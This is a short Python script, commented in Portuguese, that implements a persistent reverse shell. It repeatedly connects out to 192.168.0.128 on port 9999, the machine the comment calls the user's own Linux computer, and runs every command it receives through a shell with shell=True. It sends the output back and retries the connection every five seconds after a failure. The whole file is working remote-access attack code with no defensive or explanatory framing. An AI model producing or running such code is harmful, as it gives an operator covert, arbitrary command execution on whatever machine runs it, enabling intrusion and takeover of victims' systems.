import socket
import subprocess
import time

IP_DO_LINUX = '192.168.0.128'  # O IP do seu computador Linux
PORTA_DO_LINUX = 9999

while True:
    try:
        cliente = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        cliente.connect((IP_DO_LINUX, PORTA_DO_LINUX))
        while True:
            comando_recebido = cliente.recv(4096).decode()
            if not comando_recebido:
                break
            
            execucao = subprocess.Popen(comando_recebido, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            saida, erro = execucao.communicate()

            resposta = saida + erro
            if not resposta:
                resposta = b"Comando executado.\n"
                
            cliente.send(resposta)
    except Exception:
        time.sleep(5)
